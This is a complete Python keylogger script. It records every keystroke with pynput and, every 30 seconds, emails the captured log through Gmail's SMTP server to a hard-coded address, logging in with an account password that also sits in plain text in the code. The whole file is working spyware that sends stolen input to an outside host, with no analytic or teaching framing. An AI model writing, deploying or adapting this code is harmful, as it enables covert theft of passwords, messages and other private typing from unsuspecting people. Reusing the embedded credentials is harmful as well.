import pynput.keyboard
import smtplib
import threading

log = ""
def callback_function(key):
    global log
    try:
        log = log + str(key.char)
    except AttributeError:
        if key == key.space:
            log = log + " "
        else:
            log = log + str(key)
    except:
        pass
    print(log)

def send_email(email, password, message):
    email_server = smtplib.SMTP("smtp.gmail.com",587)
    email_server.starttls()
    email_server.login(email, password)
    email_server.sendmail(email,email,message)
    email_server.quit()



keylogger_listener = pynput.keyboard.Listener(on_press=callback_function)

def thread_function():
    global log
    send_email("noisybooy01@gmail.com", "jeltrjxkjvhqqfov", log.encode("utf-8"))
    timer_object = threading.Timer(30, thread_function)
    timer_object.start()

#threading
with keylogger_listener:
    thread_function()
    keylogger_listener.join()

